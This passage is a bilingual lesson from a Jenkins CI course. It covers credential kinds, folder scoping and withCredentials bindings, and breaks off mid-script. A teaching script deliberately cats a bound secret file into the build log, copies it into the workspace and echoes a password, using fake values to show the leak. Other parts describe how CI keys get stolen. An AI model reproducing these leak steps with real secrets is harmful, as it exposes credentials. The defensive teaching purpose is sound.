<p>A folder is a container for jobs (needs the Folders plugin). Each folder has its own credential store. The Jenkins security page says: credentials defined for a folder are only available to Pipelines run from that folder, and each credential should be defined at the <strong>lowest possible level</strong>.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Root (/)</span><span class="lz-v">agent-ssh-key (System: jobs cannot use it) · cty-npm-token (Global: every job)</span></div>
<div class="lz-layer"><span class="lz-k">/doi-web</span><span class="lz-v">labflow-registry — seen by jobs in doi-web and its subfolders</span></div>
<div class="lz-layer"><span class="lz-k">/doi-web/prod</span><span class="lz-v">labflow-vps-key, labflow-env — seen only by jobs in prod</span></div>
<div class="lz-layer"><span class="lz-k">/doi-mobile</span><span class="lz-v">mobile-sign-pass — the web team cannot see it, and vice versa</span></div>
</div>
<p>Follow the path: a job searches its own folder, then the parent, up to the root. <strong>It never looks down into child folders or sideways into sibling folders.</strong> <code>01-ai-thay-gi.mjs</code> ("who sees what") applies that rule to <code>kho.yaml</code> ("the store"; run <code>npm install js-yaml@4</code> in <code>b42</code>). In its output, <em>được, lấy từ</em> means "OK, taken from", <em>KHÔNG THẤY</em> "not visible", <em>SAI LOẠI</em> "wrong kind", <em>KHÔNG DÙNG ĐƯỢC</em> "cannot be used", <em>TRÙNG ID</em> "duplicate ID":</p>
<pre><code class="language-yaml"># Credential store layout of a made-up company. Names and kinds ONLY, no values.
kho:
  - noi: /
    credentials:
      - { id: agent-ssh-key, loai: ssh, scope: system }
      - { id: cty-npm-token, loai: secret-text, scope: global }
  - noi: /doi-web
    credentials:
      - { id: labflow-registry, loai: username-password, scope: global }
  - noi: /doi-web/prod
    credentials:
      - { id: labflow-vps-key, loai: ssh, scope: global }
      - { id: labflow-env, loai: secret-file, scope: global }
  - noi: /doi-mobile
    credentials:
      - { id: mobile-sign-pass, loai: secret-text, scope: global }
jobs:
  - ten: /doi-web/labflow-pr
    xin:
      - { id: cty-npm-token, binding: string }
      - { id: labflow-registry, binding: usernamePassword }
      - { id: labflow-vps-key, binding: sshUserPrivateKey }
  - ten: /doi-web/prod/labflow-deploy
    xin:
      - { id: labflow-registry, binding: usernamePassword }
      - { id: labflow-vps-key, binding: sshUserPrivateKey }
      - { id: labflow-env, binding: string }
  - ten: /doi-mobile/app-build
    xin:
      - { id: labflow-registry, binding: usernamePassword }
      - { id: agent-ssh-key, binding: sshUserPrivateKey }
      - { id: mobile-sign-pass, binding: string }</code></pre>
<pre><code class="language-javascript">// SIMULATION: which job sees which credential, and whether the binding matches the kind.
import fs from 'node:fs';
import yaml from 'js-yaml';

const { kho, jobs } = yaml.load(fs.readFileSync(new URL('kho.yaml', import.meta.url), 'utf8'));
const hopLoai = {
  string: 'secret-text',
  usernamePassword: 'username-password',
  file: 'secret-file',
  sshUserPrivateKey: 'ssh',
};

// where a job may search: its folder, then the parent, ... up to the root "/"
function toTien(job) {
  const phan = job.split('/').filter(Boolean).slice(0, -1);
  const ds = phan.map((_, i) =&gt; '/' + phan.slice(0, phan.length - i).join('/'));
  return [...ds, '/'];
}

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo credentials-plugin, docs/user.adoc');
for (const job of jobs) {
  console.log(&#96;== job &#36;{job.ten}&#96;);
  const noiThay = toTien(job.ten);
  for (const { id, binding } of job.xin) {
    const thay = kho
      .filter((k) =&gt; noiThay.includes(k.noi))
      .flatMap((k) =&gt; k.credentials.filter((c) =&gt; c.id === id).map((c) =&gt; ({ ...c, noi: k.noi })));
    const dung = thay.filter((c) =&gt; c.scope === 'global');
    let ket;
    if (thay.length === 0) ket = 'KHÔNG THẤY (không nằm trên đường từ job lên gốc)';
    else if (dung.length === 0) ket = 'KHÔNG DÙNG ĐƯỢC (phạm vi system, job không được dùng)';
    else if (dung.length &gt; 1) ket = 'TRÙNG ID ở nhiều tầng, đổi tên đi';
    else if (dung[0].loai !== hopLoai[binding]) ket = &#96;SAI LOẠI: kho là &#36;{dung[0].loai}, binding đòi &#36;{hopLoai[binding]}&#96;;
    else ket = &#96;được, lấy từ &#36;{dung[0].noi}&#96;;
    console.log(&#96;  &#36;{binding}(&#36;{id}): &#36;{ket}&#96;);
  }
}</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo credentials-plugin, docs/user.adoc
== job /doi-web/labflow-pr
  string(cty-npm-token): được, lấy từ /
  usernamePassword(labflow-registry): được, lấy từ /doi-web
  sshUserPrivateKey(labflow-vps-key): KHÔNG THẤY (không nằm trên đường từ job lên gốc)
== job /doi-web/prod/labflow-deploy
  usernamePassword(labflow-registry): được, lấy từ /doi-web
  sshUserPrivateKey(labflow-vps-key): được, lấy từ /doi-web/prod
  string(labflow-env): SAI LOẠI: kho là secret-file, binding đòi secret-text
== job /doi-mobile/app-build
  usernamePassword(labflow-registry): KHÔNG THẤY (không nằm trên đường từ job lên gốc)
  sshUserPrivateKey(agent-ssh-key): KHÔNG DÙNG ĐƯỢC (phạm vi system, job không được dùng)
  string(mobile-sign-pass): được, lấy từ /doi-mobile</div>
<p>Four bad results here are worth memorising:</p>
<ul>
<li><code>labflow-pr</code> asks for the VPS key: <strong>not visible</strong>, because it lives in the child folder <code>prod</code>. This is what you <em>want</em>.</li>
<li><code>labflow-deploy</code> calls <code>string</code> on a Secret file: <strong>wrong kind</strong>.</li>
<li><code>app-build</code> asks for the web team's registry: not visible, it is a sibling folder.</li>
<li><code>app-build</code> asks for the agent connection key: <strong>system scope</strong>.</li>
</ul>
<p>The simulation leaves out: user permissions, domains, per-user credential stores, and plugins that run builds under the identity of the person who clicked.</p>
<div class="callout warn"><p><strong>Duplicate IDs: Jenkins will not save you.</strong> Real Jenkins raises no error for this duplicate; it silently takes one of the two copies, so you can use the wrong secret while the build stays green. The <code>TRÙNG ID</code> ("duplicate ID") line is a warning from this simulation only. Example: the root store and folder <code>doi-web</code> both hold <code>labflow-registry</code> with different accounts; the job still signs in, possibly with the account you did not mean to use. Avoid it: define each ID at one level only.</p></div>
<div class="callout danger"><p><strong>Attacker's view: a folder stops jobs outside it, not people who can change jobs inside it.</strong> Anyone who can push a Jenkinsfile change that a job in <code>prod</code> will run can use the keys in <code>prod</code>. So a production folder should hold no multibranch job (builds every branch automatically) and no pull request build, only deploy jobs from a protected branch. Job-editing and credential-creation permissions per folder are in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">lesson 5.5</a>; isolating build machines is in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">lesson 3.3</a>.</p></div>
<p><strong>A real incident:</strong> according to Codecov's security update page (2021), the Bash Uploader script that many pipelines downloaded and ran had been modified to send CI environment variables elsewhere; customers were told to replace their secrets. Applied here: every variable you have bound is within reach of every command in the block. <code>environment</code> at the top of the pipeline means a downloaded script in the test stage also holds the deploy key. Bind late, bind narrowly, close early.</p>

<h3>The three platforms side by side</h3>
<table>
<thead><tr><th>Idea</th><th>Jenkins</th><th>GitHub Actions</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Shape of a secret</td><td>Several structured kinds</td><td>A secret is a string</td><td>Variable of type Variable or File</td></tr>
<tr><td>Levels</td><td>Root, folder, subfolder</td><td>Organisation, repository, environment</td><td>Instance, group, project</td></tr>
<tr><td>Into a step</td><td><code>withCredentials</code>, <code>credentials()</code></td><td><code>&#36;{{ secrets.NAME }}</code> in <code>env</code> or <code>with</code></td><td>Environment variables of the job</td></tr>
</tbody>
</table>
<p>GitLab variables are covered in depth in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>.</p>

<h3>On your own Jenkins lab</h3>
<p>Use <strong>fake</strong> values only. Create a practice SSH key and env file:</p>
<pre><code class="language-bash">mkdir -p gia &amp;&amp; cd gia
ssh-keygen -t ed25519 -N '' -C khoa-tap -f ./khoa-tap
printf 'APP_KEY=gia-tri-bia-ra&#92;nMODE=lab&#92;n' &gt; labflow.env</code></pre>
<p>If the <code>labflow-thu-token</code> credential from lesson 4.1 is still in the root store, delete it first to avoid a duplicate ID.</p>
<p>In the UI: New Item → Folder, name it <code>doi-web</code>. Open the folder, go to its Credentials entry, choose the store that belongs to the folder, domain Global, and Add Credentials four times:</p>
<table>
<thead><tr><th>ID</th><th>Kind</th><th>What to enter</th></tr></thead>
<tbody>
<tr><td><code>labflow-registry</code></td><td>Username with password</td><td><code>robot-ci</code> and an invented password</td></tr>
<tr><td><code>labflow-thu-token</code></td><td>Secret text</td><td><code>chuoi-gia-de-hoc</code></td></tr>
<tr><td><code>labflow-env</code></td><td>Secret file</td><td>Upload <code>gia/labflow.env</code></td></tr>
<tr><td><code>labflow-vps-key</code></td><td>SSH Username with private key</td><td>Username <code>deploy</code>, paste the content of <code>gia/khoa-tap</code></td></tr>
</tbody>
</table>
<p>Create a Pipeline job <strong>inside</strong> <code>doi-web</code>, paste <code>Jenkinsfile.bon-loai</code>, press Build. Then create an identical job <strong>outside</strong> the folder and build it.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> the job inside the folder succeeds; the log has the line <code>registry: du hai bien</code> (both variables present), a number equal to the token length, the count of non-empty lines of the env file (2), the line <code>khoa SSH doc duoc</code> (key readable; if the agent has <code>ssh-keygen</code>), and the outside-the-block line says <code>khong co</code> (absent). The job outside the folder fails and the message names the ID it could not find. <strong>Done when:</strong> the same Jenkinsfile, differing only in where it stands, gives those two results. Afterwards delete the four credentials and the practice key.</p></div>

<h3>What if…?</h3>
<ul>
<li><strong>What if</strong> you move a job to another folder? It loses its path to the old folder's credentials. List the IDs the Jenkinsfile calls before moving.</li>
<li><strong>What if</strong> two teams need the same token? Do not make two copies (one gets missed at rotation). Put it in the nearest common parent folder, and accept that every job below sees it.</li>
<li><strong>What if</strong> each environment has its own key? Use two folders, <code>staging</code> and <code>prod</code>, or two IDs with an environment suffix. Two folders are clearer because a misplacement shows at once.</li>
<li><strong>What if</strong> the agent runs Windows? Reading variables in <code>bat</code> or <code>powershell</code> differs from <code>sh</code>. Use the Snippet Generator and the step documentation; do not copy the <code>sh</code> lines.</li>
</ul>

<h3>And cuongthai.com?</h3>
<div class="note-ct"><p>Today the secrets of cuongthai.com live in a <code>.env</code> file on the VPS; images are built on the home machine, deployment is a script run by hand, and GitHub Actions mostly does lint and type checks. If that work ever moved to Jenkins, you now know the translation: the image push account is Username with password, the key into the VPS is a dedicated deploy SSH key, and the <code>.env</code> file (if the pipeline really had to hold it) is a Secret file. But for one person and one VPS, leaving <code>.env</code> on the server and never giving it to CI is still the leaner choice. Scopes and folders pay off when there are many people, many teams, and some who must not touch production.</p></div>

<h3>How companies do it</h3>
<ul>
<li>One folder per customer or project; inside it, <code>prod</code> is separated from build and test. In an outsourcing company, one customer's keys must not be visible to another customer's jobs.</li>
<li>Very few people hold <em>Credentials &gt; Create</em>; the Jenkins security page advises severely limiting it.</li>
<li>IDs follow a <code>project-environment-purpose</code> convention and are not duplicated across levels.</li>
<li>Jenkinsfile changes are reviewed, especially lines adding a new <code>credentialsId</code>.</li>
<li>Interns are often given "the pipeline went red after the job was moved". The method: read the ID in the log, check which folder the job is in, walk up to the root looking for the ID on that path, then compare Kind with binding.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>1. (Intern/fresher) "Which credential kinds does Jenkins have, and which do you use for an SSH key?"</strong> Sample answer: "Secret text, Username with password, Secret file, SSH Username with private key, Certificate. An SSH key uses the SSH kind, called with <code>sshUserPrivateKey</code> or <code>sshagent</code>." Follow-up: <em>why not paste it into Secret text?</em> A multi-line key breaks easily, and <code>ssh</code> needs a file. Common mistake: "just store it as an environment variable".</p>
<p><strong>2. (Intern/fresher) "How do <code>credentials()</code> and <code>withCredentials</code> differ?"</strong> Sample answer: "<code>credentials()</code> is written in a declarative <code>environment</code>, lasts for the stage or the whole pipeline, and supports fewer kinds. <code>withCredentials</code> is a step that wraps exactly the part that needs it and supports many bindings." Follow-up: <em>why prefer a narrow reach?</em> So that fewer commands can touch the secret. Common mistake: saying they are identical.</p>
<p><strong>3. (1–2 years) "How do you stop team A using team B's keys?"</strong> Sample answer: "Credentials in each team's folder store, permissions per folder, no team key in the root store." Follow-up: <em>can domains do that?</em> No, a domain is not an access restriction. Common mistake: only suggesting hard-to-guess IDs.</p>
<p><strong>4. (3+ years) "Folders are separated. How can a production key still be taken?"</strong> Sample answer: "Someone who can change the Jenkinsfile or job configuration in that folder, a dependency running inside the block, another build on the same machine reading the temporary file, a Jenkins administrator. Block these with review and protected branches, dedicated single-executor or disposable agents, narrow binding, minimal admin rights." Follow-up: <em>what do folders not solve?</em> Long-lived secrets; that is <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">lesson 4.4</a>. Common mistake: "Jenkins encrypts, so nobody can get them".</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node 01-ai-thay-gi.mjs</code>. Before reading the output, guess each line.</li>
<li>In <code>kho.yaml</code>, change the last request of job <code>labflow-deploy</code> from <code>binding: string</code> to <code>binding: file</code> and run again.</li>
<li>Add to the root store a line <code>- { id: labflow-registry, loai: username-password, scope: global }</code> (someone "copied it for convenience"). Run again and explain why the simulation reports a duplicate for the web team while the mobile team can now use it. Note: real Jenkins raises no error for this duplicate; it silently takes one of the two copies, so you can use the wrong secret while the build stays green. The <code>TRÙNG ID</code> line is a warning from this simulation only; the web team does not lose access.</li>
<li>Clean up the copy yourself: add <code>rm -f ban-sao.env</code> at the end of <code>sau.sh</code>. In <code>02-vong-doi-binding.mjs</code>, replace the last two lines of the <code>try</code> block (read <code>ban-sao.env</code>, then print) with <code>console.log(&#96;  bản sao còn: &#36;{fs.existsSync(path.join(ws, 'ban-sao.env')) ? 'CÓ' : 'KHÔNG'}&#96;);</code>, and run it.</li>
<li>Do the "Jenkins lab" part if Jenkins is running on your machine.</li>
</ol>
<p><strong>Done when:</strong> after step 2 the <code>labflow-env</code> line says <code>được, lấy từ /doi-web/prod</code>; after step 3 both <code>doi-web</code> jobs report <code>TRÙNG ID</code> and <code>app-build</code> says <code>được, lấy từ /</code>. After step 4 the last line reads <code>bản sao còn: KHÔNG</code> ("copy still there: NO").</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Kind</span><span class="v">Decides the input fields and the binding used to get the value out.</span></div>
<div class="kv"><span class="k">Binding</span><span class="v">The way a credential becomes an environment variable or a temporary file.</span></div>
<div class="kv"><span class="k">withCredentials</span><span class="v">Binds credentials only inside its braces.</span></div>
<div class="kv"><span class="k">Scope</span><span class="v">System for Jenkins itself; Global for the holding place and everything below.</span></div>
<div class="kv"><span class="k">Folder</span><span class="v">Container for jobs with its own credential store, used to separate teams and environments.</span></div>
<div class="kv"><span class="k">Private key</span><span class="v">The secret half of an SSH key pair; whoever holds it can sign in.</span></div>
<div class="kv"><span class="k">ssh-agent</span><span class="v">A process that keeps keys in memory for the ssh command.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Choose the Kind by the shape of the secret: string, name and password pair, file, SSH key.</li>
<li><code>file</code> and <code>sshUserPrivateKey</code> give you a path, not the content; file content is not masked in the log.</li>
<li><code>withCredentials</code> limits the variables to the block, but does not recall what a command copied away.</li>
<li>System is for Jenkins; Global means "here and everything below".</li>
<li>A job only searches from its folder up to the root; define credentials at the lowest possible level.</li>
<li>A folder cannot stop someone who can change a job inside it.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Kinds, the two scopes, the default domain and the ID rules.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/credentials-binding/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Pipeline step reference — Credentials Binding</span><span class="lc-sub">Every binding, its parameter names and the warnings about temporary files.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">Handling credentials: credentials(), the _USR and _PSW variables, interpolation.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins security — Credentials</span><span class="lc-sub">Define each credential at the lowest level; limit who may create them.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/credentials-plugin/blob/master/docs/user.adoc" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Credentials plugin — user guide</span><span class="lc-sub">Stores, System and Global scope, folder stores, why domains do not restrict access.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/ssh-agent/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">SSH Agent plugin</span><span class="lc-sub">The sshagent step and what the agent machine needs.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov security update (2021)</span><span class="lc-sub">The official account of the modified uploader script.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 4 · Bài 4.2 · Loại credential và phạm vi</span>
<h2>Chọn đúng loại, đặt đúng tầng, mở đúng khối: ba quyết định cho mỗi bí mật trong Jenkins</h2>
<p class="lead">Bài này trả lời: cất mật khẩu, token, tệp cấu hình và khoá SSH vào kho Jenkins theo loại nào, để ở tầng nào thì job nào thấy được, và gọi ra bằng <code>withCredentials</code> thế nào. Học xong, bạn sửa được một pipeline đỏ vì "không tìm thấy credential" hoặc "sai loại", và biết xếp kho theo đội bằng folder (thư mục chứa job).</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): bạn chép một stage deploy đang chạy tốt ở job của đội web sang job của đội mobile. Build đỏ, log báo không tìm thấy credential, trong khi bạn "thấy rõ nó có trong Jenkins". Nó có thật. Nó chỉ nằm ở một tầng mà job của bạn không nhìn tới.</p>

<h3>Nối với bài trước</h3>
<p>Nhắc lại từ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-1-neu-da-hoc">bài 4.1</a>: credential là một bản ghi trong kho trên controller (máy điều phối của Jenkins), Jenkinsfile chỉ gọi nó bằng ID (mã định danh), và dấu <code>****</code> trong log không ngăn được lệnh trong build mang giá trị đi.</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1</a> (che log) và <a href="/courses/deploy-vps/learn?lessonSlug=deploy-13-3-github-actions-deploy">Deploy VPS 13.3</a> (khoá SSH riêng cho việc deploy). Bài này không dạy lại hai phần đó, chỉ đặt chúng vào kho của Jenkins.</p></div>
<p>Liên tưởng cho cả bài: kho credentials là <strong>tủ chìa khoá của một toà nhà</strong>. <em>Loại</em> là hình dạng chìa (thẻ từ, chìa cơ, mã số). <em>Phạm vi và folder</em> là tủ đặt ở tầng nào: tủ sảnh thì cả toà dùng, tủ tầng 3 thì chỉ người tầng 3 tới được. <em><code>withCredentials</code></em> là phiếu mượn: cầm chìa trong lúc làm một việc, xong thì trả.</p>

<h3>Bốn loại bạn sẽ gặp (và một loại thỉnh thoảng gặp)</h3>
<p>Khi bấm Add Credentials, ô <strong>Kind</strong> (loại) quyết định kho hỏi bạn những ô nào, và pipeline lấy ra bằng <strong>binding</strong> (phép gắn bí mật vào biến) nào. Chọn sai loại thì giá trị vẫn lưu được, nhưng bước gắn sẽ hỏng.</p>
<table>
<thead><tr><th>Kind trên giao diện</th><th>Dùng cho</th><th>Binding</th><th>Biến nhận được</th></tr></thead>
<tbody>
<tr><td>Secret text (một chuỗi bí mật)</td><td>API token, personal access token (token cá nhân)</td><td><code>string</code></td><td>Chính chuỗi đó</td></tr>
<tr><td>Username with password (tên và mật khẩu)</td><td>Registry ảnh, Git qua HTTPS, tài khoản cơ sở dữ liệu</td><td><code>usernamePassword</code> hoặc <code>usernameColonPassword</code></td><td>Hai biến, hoặc một biến dạng <code>tên:mật-khẩu</code></td></tr>
<tr><td>Secret file (một tệp bí mật)</td><td><code>.env</code>, kubeconfig (tệp đăng nhập cụm Kubernetes), keystore (kho khoá ký app)</td><td><code>file</code></td><td><strong>Đường dẫn</strong> tới tệp tạm</td></tr>
<tr><td>SSH Username with private key (tên và khoá riêng SSH)</td><td>SSH vào máy chủ, Git qua SSH</td><td><code>sshUserPrivateKey</code></td><td><strong>Đường dẫn</strong> tệp khoá; tuỳ chọn: tên người dùng, passphrase (mật khẩu của khoá)</td></tr>
<tr><td>Certificate (chứng chỉ PKCS#12)</td><td>Dịch vụ đòi chứng chỉ phía client</td><td><code>certificate</code></td><td>Đường dẫn keystore; tuỳ chọn: alias, mật khẩu</td></tr>
</tbody>
</table>
<p>Tên trên giao diện có thể khác chút giữa các bản (tài liệu viết "Username and password"). Cái ổn định là tên binding trong mã.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Bí mật là MỘT chuỗi?</div><div class="lz-nsub">Secret text → <code>string</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Là CẶP tên + mật khẩu đi cùng nhau?</div><div class="lz-nsub">Username with password → <code>usernamePassword</code>. Đừng tách thành hai Secret text.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chương trình đòi một TỆP?</div><div class="lz-nsub">Secret file → <code>file</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Là khoá để SSH?</div><div class="lz-nsub">SSH Username with private key → <code>sshUserPrivateKey</code> hoặc <code>sshagent</code>.</div></div></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — dán nội dung tệp <code>.env</code> hay khoá SSH vào Secret text.</strong> Secret text sinh ra cho một chuỗi ngắn một dòng. Tệp nhiều dòng dán vào đó rất dễ hỏng xuống dòng, và chương trình cần đường dẫn tệp lại nhận cả nội dung. Cách tránh: nội dung là tệp thì chọn Secret file; khoá SSH thì chọn đúng loại SSH.</p></div>

<h3>withCredentials: mượn trong một khối</h3>
<p><code>withCredentials</code> là một step (bước) của plugin (phần cắm thêm) Credentials Binding. Nó nhận một danh sách binding, đặt biến môi trường, chạy phần trong cặp ngoặc, và biến chỉ có hiệu lực trong đó. Lưu thành <code>Jenkinsfile.bon-loai</code> (tệp này dùng cả bốn loại):</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Bon loai') {
      steps {
        withCredentials([
          usernamePassword(credentialsId: 'labflow-registry',
                           usernameVariable: 'REG_USR', passwordVariable: 'REG_PSW'),
          string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN'),
          file(credentialsId: 'labflow-env', variable: 'ENV_FILE'),
          sshUserPrivateKey(credentialsId: 'labflow-vps-key',
                            keyFileVariable: 'SSH_KEY', usernameVariable: 'SSH_USER')
        ]) {
          sh '''
            set +x
            test -n "$REG_USR" &amp;&amp; test -n "$REG_PSW" &amp;&amp; echo "registry: du hai bien"
            printf %s "$API_TOKEN" | wc -c
            grep -c . "$ENV_FILE"
            ssh-keygen -y -f "$SSH_KEY" &gt; /dev/null &amp;&amp; echo "khoa SSH doc duoc"
          '''
        }
        sh 'echo "ngoai khoi: &#36;{API_TOKEN:-khong co}"'
      }
    }
  }
}</code></pre>
<p>(Không chạy trong bài — máy soạn không có Jenkins.) Đọc từ trên xuống:</p>
<ul>
<li><code>credentialsId</code> là ID trong kho. Các tham số còn lại (<code>variable</code>, <code>usernameVariable</code>, <code>keyFileVariable</code>…) là <strong>tên biến do bạn đặt</strong>.</li>
<li>Khối <code>sh</code> nằm trong <strong>nháy đơn</strong> (ba dấu <code>'''</code>), nên Groovy (ngôn ngữ của Jenkinsfile) không chèn giá trị vào lệnh; shell tự đọc biến. Chuyện nháy kép làm lộ thế nào học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">bài 4.3</a>.</li>
<li><code>set +x</code> tắt việc shell in lại từng lệnh trước khi chạy. Trang plugin khuyên mở đầu script có bí mật bằng dòng này.</li>
<li>Với <code>file</code> và <code>sshUserPrivateKey</code>, biến giữ đường dẫn. Đường dẫn có thể hiện thành <code>****</code>; nội dung tệp KHÔNG được che, <code>cat "&#36;ENV_FILE"</code> in nguyên bí mật ra log.</li>
</ul>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Tìm ID</span><span class="lz-d">Jenkins tìm credential mà job này được phép thấy. Không thấy thì build đỏ.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Chuẩn bị</span><span class="lz-d">Chuỗi thành biến môi trường; tệp và khoá được chép ra tệp tạm trên agent (máy chạy build).</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Chạy khối</span><span class="lz-d">Lệnh đọc biến. Giá trị của biến bí mật (chuỗi, mật khẩu, đường dẫn tệp) in ra log thành ****; nội dung secret file và khoá SSH thì không.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Ra khỏi khối</span><span class="lz-d">Biến không còn, tệp tạm của credential bị xoá ngay. Thứ lệnh của bạn đã chép đi thì vẫn còn.</span></div>
</div>

<h3>Chạy thử từng bước: nhìn một khối binding mở và đóng</h3>
<p>Máy soạn không có Jenkins, nên ta mô phỏng bằng Node. Phần thật: script bash, tệp tạm, và một "registry" giả nghe trên <code>127.0.0.1:20405</code>. Cần lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (Node 22 trở lên; macOS, Linux hoặc WSL trên Windows). Tạo thư mục <code>jgc-lab/b42</code>. Lưu <code>dung.sh</code> (bước nằm trong khối):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Bước NẰM TRONG khối binding. Các biến do chương trình gọi đặt.
set -euo pipefail

echo "mật khẩu registry: $REG_PSW"
printf 'user = "%s:%s"&#92;n' "$REG_USR" "$REG_PSW" |
  curl -sS --noproxy '*' --max-time 5 -o /dev/null -w 'registry trả HTTP %{http_code}&#92;n' -K - "$DICH"

echo "đường dẫn tệp: $ENV_FILE"
echo "số dòng trong tệp: $(grep -c . "$ENV_FILE")"
# CỐ Ý làm sai để thấy: nội dung secret file không được che
cat "$ENV_FILE"
cp "$ENV_FILE" ban-sao.env</code></pre>
<p>Chú ý cách đưa mật khẩu cho <code>curl</code>: qua đầu vào chuẩn với <code>-K -</code> (đọc cấu hình từ stdin), không đặt trên dòng lệnh. Tham số dòng lệnh có thể bị người dùng khác trên cùng máy nhìn thấy trong danh sách tiến trình. Lưu <code>sau.sh</code> (bước nằm ngoài khối):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Bước NẰM NGOÀI khối binding.
set -euo pipefail
echo "REG_PSW ngoài khối: &#36;{REG_PSW:-&lt;không có&gt;}"
echo "ENV_FILE ngoài khối: &#36;{ENV_FILE:-&lt;không có&gt;}"
echo "ban-sao.env còn trong workspace, số dòng: $(grep -c . ban-sao.env)"</code></pre>
<p>Và <code>02-vong-doi-binding.mjs</code> đóng vai Jenkins:</p>
<pre><code class="language-javascript">// MÔ PHỎNG vòng đời của withCredentials. Shell, tệp tạm và request HTTP (127.0.0.1) là thật.
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const CONG = 20405;
const day = (t) =&gt; fileURLToPath(new URL(t, import.meta.url));
const gia = () =&gt; 'gia-' + crypto.randomBytes(8).toString('hex'); // bí mật giả
const user = 'robot-ci';
const pass = gia();

// "registry" giả: chỉ trả 200 khi đúng user và mật khẩu (HTTP Basic)
const dung = 'Basic ' + Buffer.from(&#96;&#36;{user}:&#36;{pass}&#96;).toString('base64');
const may = http.createServer((req, res) =&gt; {
  res.statusCode = req.headers.authorization === dung ? 200 : 401;
  res.end();
});

const chay = (tep, cwd, env) =&gt; new Promise((ok, hong) =&gt; {
  const p = spawn('bash', [tep], { cwd, env });
  let ra = '';
  p.stdout.on('data', (d) =&gt; { ra += d; });
  p.stderr.on('data', (d) =&gt; { ra += d; });
  p.on('close', (ma) =&gt; (ma === 0 ? ok(ra.trimEnd()) : hong(new Error(&#96;bước hỏng, mã &#36;{ma}&#96;))));
});

const ws = fs.mkdtempSync(day('tam-ws-'));
const khoTam = fs.mkdtempSync(day('tam-secret-')); // đóng vai thư mục tạm cạnh workspace
const hen = setTimeout(() =&gt; process.exit(1), 15000);

try {
  await new Promise((ok) =&gt; may.listen(CONG, '127.0.0.1', ok));
  const goc = { PATH: process.env.PATH };

  // vào khối: chép secret file ra tệp tạm, đặt biến
  const tepEnv = path.join(khoTam, 'labflow.env');
  const khoaApp = 'khoa-bia-khong-duoc-che'; // giá trị giả, để cố định cho dễ nhận ra
  fs.writeFileSync(tepEnv, &#96;APP_KEY=&#36;{khoaApp}&#92;nMODE=lab&#92;n&#96;, { mode: 0o600 });
  const trong = { ...goc, REG_USR: user, REG_PSW: pass, ENV_FILE: tepEnv, DICH: &#96;http://127.0.0.1:&#36;{CONG}/v2/&#96; };
  // chỉ che giá trị của BIẾN bí mật (mật khẩu, đường dẫn tệp), không che nội dung tệp
